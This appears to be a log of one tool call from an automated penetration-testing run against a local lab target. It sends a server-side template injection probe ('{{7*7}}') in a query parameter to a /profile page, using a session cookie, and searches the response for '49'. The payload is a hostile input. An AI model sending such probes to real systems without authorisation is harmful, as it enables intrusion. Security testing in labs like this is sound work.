# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Identifier**: profile_ssti_probe
- **Call ID**: 3EL7dUAvwaqxjuogN2qSL8tyvHn

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: "49"
method: GET
query-params: name={{7*7}}
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/profile)
[info] request packet (271 bytes):
GET /profile?name=%7B%7B7%2A7%7D%7D HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 145ns, connect: 145.668µs, server: 6.253211ms, total: 8.244014ms
[info] response: HTTP/1.1 200 OK (body size: 5254)
[info] request packet [size:271] saved to /home/djx/yakit-projects/temp/http-request-467698000.txt
[info] response packet [size:5498] saved to /home/djx/yakit-projects/temp/http-response-2625139062.txt
[info] response packet too large (5498 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: 49
``````````

## STDERR

(empty)
